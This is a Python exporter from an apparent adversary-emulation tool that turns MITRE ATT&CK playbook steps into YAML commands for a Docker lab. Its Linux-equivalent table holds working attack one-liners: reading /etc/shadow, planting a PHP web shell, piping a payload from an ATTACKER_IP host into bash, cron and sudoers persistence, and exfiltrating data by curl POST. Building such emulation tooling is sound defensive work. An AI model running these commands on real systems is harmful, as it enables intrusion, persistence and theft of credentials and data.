"""Playbook IR → YAML playbook (.yaml) 변환."""
import re
from typing import Dict, Any, Optional

import yaml

from .base import BaseExporter

# ── Target Mapping Engine ─────────────────────────────────────────────────────
# 기법 ID → 실행 대상(victim/attacker) 명시적 매핑 테이블
# 우선순위: 이 테이블 → tactic 키워드 추론 → 기본값(victim)
_TECHNIQUE_TARGET_MAP: Dict[str, str] = {

    # ── Initial Access: 공격자 머신에서 실행 ─────────────────────────────────
    "T1190": "attacker",     # Exploit Public-Facing App (curl attack)
    "T1566.001": "attacker", # Spearphishing Attachment
    "T1566.002": "attacker", # Spearphishing Link
    "T1133": "attacker",     # External Remote Services
    "T1078": "attacker",     # Valid Accounts (외부 로그인 시도)

    # ── C2 / Tool Delivery: 공격자 머신에서 실행 ─────────────────────────────
    "T1105": "attacker",     # Ingress Tool Transfer (rsync/wget push)
    "T1570": "attacker",     # Lateral Tool Transfer
    "T1071.001": "attacker", # Web Protocol C2
    "T1071.004": "attacker", # DNS C2
    "T1095": "attacker",     # Non-App Layer Protocol C2
    "T1219": "attacker",     # Remote Access Software
    "T1110.001": "attacker", # Brute Force (공격자에서 시도)
    "T1110.003": "attacker", # Password Spraying

    # ── Discovery: 피해자 머신에서 실행 (post-exploitation) ──────────────────
    "T1082": "victim",       # System Information Discovery
    "T1016": "victim",       # System Network Configuration Discovery
    "T1018": "victim",       # Remote System Discovery
    "T1057": "victim",       # Process Discovery
    "T1083": "victim",       # File and Directory Discovery
    "T1087": "victim",       # Account Discovery
    "T1087.001": "victim",   # Local Account Discovery
    "T1049": "victim",       # System Network Connections Discovery
    "T1033": "victim",       # System Owner/User Discovery
    "T1007": "victim",       # System Service Discovery
    "T1046": "victim",       # Network Service Scanning
    "T1069": "victim",       # Permission Groups Discovery
    "T1124": "victim",       # System Time Discovery

    # ── Credential Access: 피해자 머신에서 실행 ──────────────────────────────
    "T1003.001": "victim",   # LSASS → /etc/shadow
    "T1003.003": "victim",   # NTDS → /etc/shadow
    "T1552.001": "victim",   # Credentials In Files
    "T1552.004": "victim",   # Private Keys
    "T1555": "victim",       # Credentials from Password Stores

    # ── Persistence: 피해자 머신에서 실행 ────────────────────────────────────
    "T1547.001": "victim",   # Registry Run Key / .bashrc
    "T1543.003": "victim",   # Windows Service / systemd
    "T1053.005": "victim",   # Scheduled Task / cron
    "T1505.003": "victim",   # Web Shell
    "T1136.001": "victim",   # Create Local Account
    "T1136.002": "victim",   # Create Domain Account
    "T1098": "victim",       # Account Manipulation

    # ── Privilege Escalation: 피해자 머신에서 실행 ───────────────────────────
    "T1548.002": "victim",   # UAC Bypass / SUID
    "T1134.001": "victim",   # Token Impersonation / sudo
    "T1055": "victim",       # Process Injection
    "T1068": "victim",       # Exploitation for Privilege Escalation

    # ── Defense Evasion: 피해자 머신에서 실행 ────────────────────────────────
    "T1562.001": "victim",   # Disable or Modify Tools
    "T1070.004": "victim",   # File Deletion
    "T1218.011": "victim",   # Rundll32 / ld.so
    "T1484.001": "victim",   # Group Policy / sudoers
    "T1027": "victim",       # Obfuscated Files
    "T1140": "victim",       # Deobfuscate/Decode

    # ── Lateral Movement: 피해자(피벗) 또는 공격자에서 실행 ──────────────────
    "T1021.001": "victim",   # RDP/SSH (피벗 포인트에서)
    "T1021.002": "victim",   # SMB/Admin Shares
    "T1021.004": "victim",   # SSH

    # ── Collection: 피해자 머신에서 실행 ─────────────────────────────────────
    "T1560.001": "victim",   # Archive via Utility
    "T1005": "victim",       # Data from Local System
    "T1074.001": "victim",   # Local Data Staging

    # ── Exfiltration: 피해자 머신에서 외부로 전송 ────────────────────────────
    "T1041": "victim",       # Exfiltration Over C2 Channel
    "T1048": "victim",       # Exfiltration Over Alternative Protocol
    "T1048.003": "victim",   # Exfiltration Over Unencrypted Protocol

    # ── Execution: 대체로 피해자 머신에서 실행 ───────────────────────────────
    "T1059.001": "victim",   # PowerShell / bash
    "T1059.003": "victim",   # Windows Command Shell / bash
    "T1047": "victim",       # WMI / python subprocess
    "T1204.002": "victim",   # Malicious File Execution
    "T1486": "victim",       # Data Encrypted for Impact (ransomware)
}

# tactic 기반 추론 fallback (기법 ID 매핑이 없을 때)
# discovery는 제거 — post-exploitation discovery는 victim에서 실행
_ATTACKER_SIDE_TACTIC_NAMES = {
    "reconnaissance",
    "initial access",
    "command and control",
}

# Windows 전용 명령어 패턴 — Docker Ubuntu 환경에서 실행 불가
_WINDOWS_CMD_PATTERNS = [
    r"\bREG\s+(?:ADD|DELETE|QUERY|EXPORT)\b",  # 레지스트리 편집
    r"HKCU\\|HKLM\\|HKEY_",                    # 레지스트리 경로
    r"%[A-Z_][A-Z0-9_]*%",                      # Windows 환경변수 (%TEMP%, %USERPROFILE% 등)
    r"\bpowershell(?:\.exe)?\s+[-/]",           # PowerShell 실행
    r"\bcmd(?:\.exe)?\s+/[cCkK]\b",            # cmd.exe /c
    r"\bmstsc\b|\bcmdkey\b",                    # RDP / 자격증명 관리
    r"PathToAtomicsFolder",                     # Atomic Red Team Windows 경로 플레이스홀더
    r"C:\\Windows\\|C:\\Users\\|C:\\Temp\\|C:\\Path\\",  # Windows 절대경로
    r"\bprocdump(?:\.exe)?\b",                  # Sysinternals procdump
    r"\bmimikatz\b",                            # Mimikatz
    r"\\\\[A-Za-z0-9._-]+\\[A-Za-z]",          # UNC 경로 (\\server\share)
    r"\bnet\s+(?:view|use\s|localgroup|accounts)\b",  # Windows net 명령
    r"\bschtasks\b|\bsc\s+(?:create|start|stop)\b",   # 작업 스케줄러 / 서비스
    r"\bwmic\b|\bwmic\.exe\b",                  # WMI
    r"\bGetSystem\b|\bInvoke-MalDoc\b",         # Windows 전용 PowerShell 함수
    r"\$ENV:[A-Z]|\$Env:[A-Z]",                # PowerShell 환경변수
]

_WINDOWS_PATTERN_RE = re.compile(
    "|".join(_WINDOWS_CMD_PATTERNS), re.IGNORECASE
)

# Windows 전용 기법 → Linux 등가 bash 명령어 매핑 테이블
# 시뮬레이션 목적의 동등한 행위를 Linux bash로 표현
# IP/호스트/인증정보는 반드시 템플릿 변수({{VAR}}) 사용 — Execution Service가 런타임에 치환
_LINUX_EQUIV_MAP: Dict[str, str] = {

    # ── Credential Access ────────────────────────────────────────────
    # T1003.001: LSASS 메모리 덤프 → /etc/shadow 읽기 (동등한 자격증명 수집)
    "T1003.001": "cat /etc/shadow",

    # T1003.003: NTDS.dit 덤프 → passwd/shadow 추출
    "T1003.003": "cat /etc/passwd && cat /etc/shadow 2>/dev/null",

    # ── Persistence ──────────────────────────────────────────────────
    # T1547.001: 레지스트리 Run 키 → .bashrc 자동실행 등록
    "T1547.001": "echo 'bash /tmp/.persist.sh &' >> ~/.bashrc",

    # T1543.003: Windows 서비스 등록 → cron 기반 지속성 (컨테이너 환경: systemd 없음)
    "T1543.003": (
        "printf '[Unit]\nDescription=sim\n[Service]\nExecStart=/tmp/payload.sh\n"
        "[Install]\nWantedBy=multi-user.target\n' > /tmp/sim.service && "
        "cp /tmp/sim.service /etc/systemd/system/ && true && "
        "update-rc.d sim defaults 2>/dev/null || true"
    ),

    # T1053.005: 예약 작업(Scheduled Task) → cron 등록
    "T1053.005": "echo '* * * * * /tmp/payload.sh' | crontab -",

    # T1505.003: 웹셸 업로드 → 웹루트에 PHP 웹셸 생성
    "T1505.003": (
        "echo '<?php system($_GET[\"cmd\"]); ?>' > /var/www/html/shell.php && "
        "chmod 644 /var/www/html/shell.php"
    ),

    # ── Execution ────────────────────────────────────────────────────
    # T1059.001: PowerShell 실행 → bash 스크립트 실행
    "T1059.001": "bash -c 'curl -sk http://{{ATTACKER_IP}}/payload.sh | bash'",

    # T1059.003: Windows Command Shell → bash
    "T1059.003": "bash -c 'id && whoami && hostname && uname -a'",

    # T1047: WMI → Python subprocess (원격 명령 실행 동등 행위)
    "T1047": "python3 -c \"import subprocess; print(subprocess.check_output(['id']).decode())\"",

    # T1204.002: 악성 파일 실행 → 다운로드 후 실행
    "T1204.002": (
        "curl -sk http://{{ATTACKER_IP}}/payload -o /tmp/payload && "
        "chmod +x /tmp/payload && /tmp/payload"
    ),

    # ── Lateral Movement ─────────────────────────────────────────────
    # T1021.001: RDP → SSH (동등한 원격 접속)
    "T1021.001": (
        "ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 "
        "{{VICTIM_USER}}@{{VICTIM_IP}}"
    ),

    # T1021.002: SMB/Windows Admin Shares → Samba 클라이언트
    "T1021.002": (
        "smbclient //{{VICTIM_IP}}/C$ -U '{{VICTIM_USER}}%{{VICTIM_PASSWORD}}' "
        "-c 'ls' 2>/dev/null"
    ),

    # T1570: Lateral Tool Transfer → SCP 파일 전송
    "T1570": (
        "scp -o StrictHostKeyChecking=no /tmp/payload "
        "{{VICTIM_USER}}@{{VICTIM_IP}}:/tmp/payload"
    ),

    # ── Privilege Escalation ─────────────────────────────────────────
    # T1548.002: UAC 우회 → SUID 바이너리 탐색 (Linux 권한 상승 등가)
    "T1548.002": "find / -perm -4000 -type f 2>/dev/null | head -20",

    # T1134.001: 토큰 탈취 → sudo 권한 확인 후 상승 시도
    "T1134.001": "sudo -l 2>/dev/null && sudo -u root bash -i 2>/dev/null || su - root",

    # T1055: 프로세스 인젝션 → LD_PRELOAD 인젝션
    "T1055": "LD_PRELOAD=/tmp/mallib.so ls /tmp 2>/dev/null",

    # ── Defense Evasion ──────────────────────────────────────────────
    # T1218.011: Rundll32 → ld.so 공유 라이브러리 로드
    "T1218.011": "ld.so --library-path /tmp /tmp/mallib.so 2>/dev/null || true",

    # T1484.001: 그룹 정책 변경 → sudoers 수정
    "T1484.001": "echo 'ALL ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/sim 2>/dev/null",

    # ── Initial Access ───────────────────────────────────────────────
    # T1190: 공개 서비스 취약점 악용 → curl로 웹 엔드포인트 공격 시뮬레이션
    "T1190": "curl -sk -X POST http://{{VICTIM_IP}}/admin -d 'cmd=id' | head -5",

    # T1566.001: 스피어피싱 → swaks로 피싱 메일 발송 시뮬레이션
    "T1566.001": (
        "swaks --to {{VICTIM_USER}}@{{VICTIM_HOST}} --from attacker@{{ATTACKER_HOST}} "
        "--server {{VICTIM_IP}} --body 'Click: http://{{ATTACKER_IP}}/payload' 2>/dev/null || "
        "echo '[SIMULATED] spearphishing email sent'"
    ),

    # ── Exfiltration ─────────────────────────────────────────────────
    # T1041: C2 채널 유출 → curl POST로 데이터 전송
    "T1041": (
        "tar czf {{LOOT_DIR}}/loot.tar.gz /etc/passwd /etc/hostname 2>/dev/null && "
        "curl -sk -X POST http://{{ATTACKER_IP}}:8080/upload -F 'file=@{{LOOT_DIR}}/loot.tar.gz'"
    ),
}


def _get_linux_equiv(technique_id: str) -> Optional[str]:
    """기법 ID에 대한 Linux 등가 명령어 반환. 없으면 None."""
    return _LINUX_EQUIV_MAP.get(technique_id)


def _is_windows_command(command: str) -> bool:
    """Windows 전용 명령어인지 판별."""
    return bool(_WINDOWS_PATTERN_RE.search(command))


# ── Command sanitizer ─────────────────────────────────────────────────────────
# 명시적 IP → 템플릿 변수 매핑 (구체적인 것 먼저 적용)
_HARDCODED_IP_MAP = [
    ("192.168.1.100", "{{VICTIM_IP}}"),
    ("192.168.1.1",   "{{ATTACKER_IP}}"),
    ("10.10.0.3",     "{{VICTIM_IP}}"),
    ("10.10.0.2",     "{{ATTACKER_IP}}"),
]

# 위 매핑에 잡히지 않은 나머지 private IP 패턴
_PRIVATE_IP_RE = re.compile(
    r"\b(?:192\.168|172\.(?:1[6-9]|2\d|3[01])|10)\.\d{1,3}\.\d{1,3}\b"
)

# 하드코딩 외부 호스트명 → 템플릿 변수 매핑
_HARDCODED_HOST_MAP = [
    ("target.example.com",   "{{VICTIM_HOST}}"),
    ("victim.example.com",   "{{VICTIM_HOST}}"),
    ("attacker.example.com", "{{ATTACKER_HOST}}"),
]

# curl/wget 외부 URL 감지 ({{...}} 템플릿 변수가 아닌 실제 외부 도메인 포함)
# 격리 네트워크 환경에서 접근 불가 → echo BLOCKED 로 대체
_EXTERNAL_FETCH_RE = re.compile(
    r"\b(?:curl|wget)\b[^|;&\n]*https?://(?!\{\{)[a-zA-Z][a-zA-Z0-9.-]+\.[a-zA-Z]{2,}",
    re.IGNORECASE,
)


def _sanitize_command(command: str, target: str = "") -> str:
    """Docker 환경 규칙에 맞게 명령어를 후처리.

    1. systemctl → service / update-rc.d 변환 (컨테이너에 systemd 없음)
    2. 하드코딩 IP → {{VICTIM_IP}} / {{ATTACKER_IP}} 템플릿 변수 치환
       - target == "attacker": 명령 내 private IP는 피해자 주소로 간주
       - target == "victim"  : 명령 내 private IP는 공격자 C2 주소로 간주
    3. 하드코딩 외부 호스트명 → 템플릿 변수 치환
    4. 외부 URL 포함 다운로드(curl/wget) → echo BLOCKED (격리 네트워크 불가)
    """
    if not command:
        return command

    # ── 1. systemctl 변환 ─────────────────────────────────────────────
    command = re.sub(
        r"\bsystemctl\s+(start|stop|restart)\s+(\S+)",
        r"service \2 \1",
        command,
    )
    command = re.sub(
        r"\bsystemctl\s+enable\s+(\S+)",
        r"update-rc.d \1 defaults",
        command,
    )
    command = re.sub(
        r"\bsystemctl\s+disable\s+(\S+)",
        r"update-rc.d \1 remove",
        command,
    )
    command = re.sub(r"\bsystemctl\s+daemon-reload\b", "true", command)
    # catch-all: 위에서 잡히지 않은 나머지 systemctl 호출
    command = re.sub(r"\bsystemctl\b", "service", command)

    # ── 2. 하드코딩 IP → 템플릿 변수 치환 ───────────────────────────────
    # 명시적 매핑 먼저 적용
    for ip, var in _HARDCODED_IP_MAP:
        command = command.replace(ip, var)

    # 나머지 private IP: target 문맥으로 결정
    if _PRIVATE_IP_RE.search(command):
        fallback = "{{VICTIM_IP}}" if target == "attacker" else "{{ATTACKER_IP}}"
        command = _PRIVATE_IP_RE.sub(fallback, command)

    # ── 3. 하드코딩 외부 호스트명 → 템플릿 변수 치환 ─────────────────────
    for host, var in _HARDCODED_HOST_MAP:
        command = command.replace(host, var)

    # ── 4. 외부 URL 포함 다운로드 → BLOCKED placeholder ──────────────────
    # 템플릿 변수({{}})로 치환되지 않은 외부 도메인 URL을 curl/wget으로 fetch하는 명령
    if _EXTERNAL_FETCH_RE.search(command):
        return "echo '[EXTERNAL-URL-BLOCKED] 격리 네트워크에서 외부 접근 불가'"

    return command


def _to_single_line(command: str) -> str:
    """멀티라인 명령어를 한 줄로 정규화.

    처리 순서:
      1. 백슬래시 줄 이음(\\\\\\n)을 공백으로 치환
      2. 각 줄 끝의 불필요한 세미콜론 제거
      3. &&/||/| 로 끝나는 줄 뒤에는 && 를 중복 추가하지 않음
         → 기존 버그: 'fi;' + '&&' = 'fi; &&' (bash syntax error) 수정
    """
    if not command:
        return command

    # 1. 백슬래시 줄 이음 처리: \<newline> → 공백
    command = re.sub(r"\\\n\s*", " ", command)

    lines = [p.strip() for p in re.split(r"\n+", command.strip()) if p.strip()]
    if not lines:
        return command
    if len(lines) == 1:
        return lines[0].rstrip(";").rstrip()

    # 첫 줄: 끝 세미콜론 제거
    result = lines[0].rstrip(";").rstrip()

    for line in lines[1:]:
        line = line.rstrip(";").rstrip()
        if not line:
            continue
        # 이전 결과가 이미 연결자(&&, ||, |)로 끝나면 공백만 추가
        if re.search(r"(?:&&|\|\||\|)\s*$", result):
            result = result.rstrip() + " " + line
        else:
            result = result + " && " + line

    return result


def _infer_target(technique_id: str, tactic: str) -> str:
    """실행 대상(victim/attacker)을 결정.

    우선순위:
      1. _TECHNIQUE_TARGET_MAP: 기법 ID 기반 명시적 매핑
      2. _ATTACKER_SIDE_TACTIC_NAMES: tactic 키워드 fallback
      3. 기본값: victim
    """
    # 1. 기법 ID 명시적 매핑
    if technique_id in _TECHNIQUE_TARGET_MAP:
        return _TECHNIQUE_TARGET_MAP[technique_id]

    # 2. 서브기법(T1xxx.yyy) → 상위 기법(T1xxx) 매핑 재시도
    parent_id = technique_id.split(".")[0]
    if parent_id != technique_id and parent_id in _TECHNIQUE_TARGET_MAP:
        return _TECHNIQUE_TARGET_MAP[parent_id]

    # 3. tactic 이름 fallback
    if tactic.lower() in _ATTACKER_SIDE_TACTIC_NAMES:
        return "attacker"

    return "victim"


class YamlPlaybookExporter(BaseExporter):
    """Playbook IR을 시뮬레이터 실행 스키마 YAML로 변환.

    명령어 결정 우선순위:
      1. Linux atomic test 존재 → 그대로 사용
      2. Windows 명령어 감지 + Linux 등가 매핑 존재 → 매핑 명령어로 대체
      3. MANUAL(미매핑) + Linux 등가 매핑 존재  → 매핑 명령어로 대체
      4. 매핑 없음 → [WINDOWS-ONLY] 또는 [MANUAL] placeholder

    출력 스키마:
        scenario: "시나리오 이름"
        tests:
          - technique: "T1018"
            command: "nmap -sn 10.10.0.0/24"
            executor: "bash"
            target: "attacker"
            execution_mode: "docker"
    """

    def export(self, playbook_ir: Dict[str, Any]) -> str:
        tests = []

        for step in playbook_ir["steps"]:
            technique_id = step.get("technique_id", "")
            tactic = step.get("tactic", "")
            mapped = step.get("mapped", False)

            # ── target 결정: 시나리오 DSL hint 우선, fallback 자동 추론 ──────
            # _sanitize_command()에 target 문맥을 전달하기 위해 command보다 먼저 계산
            target_hint = step.get("target_hint", "")
            target = target_hint if target_hint else _infer_target(technique_id, tactic)

            if not mapped:
                # MANUAL: atomic test 없음 → Linux 등가 매핑 먼저 확인
                equiv = _get_linux_equiv(technique_id)
                if equiv:
                    command = equiv
                else:
                    command = f"echo '[MANUAL] {technique_id}'"
            else:
                raw_cmd = step.get("command", "")
                command = _to_single_line(raw_cmd)

                if _is_windows_command(command):
                    # Windows 명령어 감지 → Linux 등가 매핑 확인
                    equiv = _get_linux_equiv(technique_id)
                    if equiv:
                        command = equiv
                    else:
                        command = f"echo '[WINDOWS-ONLY] {technique_id}'"

            # ── 후처리: Docker 환경 호환성 (systemctl 변환 + IP 템플릿 변수화) ──
            command = _sanitize_command(command, target)

            # ── control 필드 (v1.1 패스스루 or 기본값) ──────────────────────
            control = step.get("control", {})
            safety = control.get("safety", "risky")
            on_fail = control.get("on_fail", "continue")
            timeout_sec = control.get("timeout_sec", 30)

            test_entry: Dict[str, Any] = {
                "step_id":        step.get("step_id", f"step-{step.get('step', 0):02d}"),
                "technique":      technique_id,
                "command":        command,
                "executor":       "bash",         # Docker Ubuntu 환경 고정
                "target":         target,
                "execution_mode": "docker",
                "safety":         safety,
                "on_fail":        on_fail,
                "timeout_sec":    timeout_sec,
                "depends_on":     step.get("depends_on", []),
            }

            tests.append(test_entry)

        doc: Dict[str, Any] = {
            "dsl_version": playbook_ir.get("dsl_version", "scenario-dsl/1.1"),
            "scenario":    playbook_ir["playbook_name"],
            "tests":       tests,
        }

        return yaml.dump(
            doc,
            allow_unicode=True,
            default_flow_style=False,
            sort_keys=False,
            width=120,
            indent=2,
        )
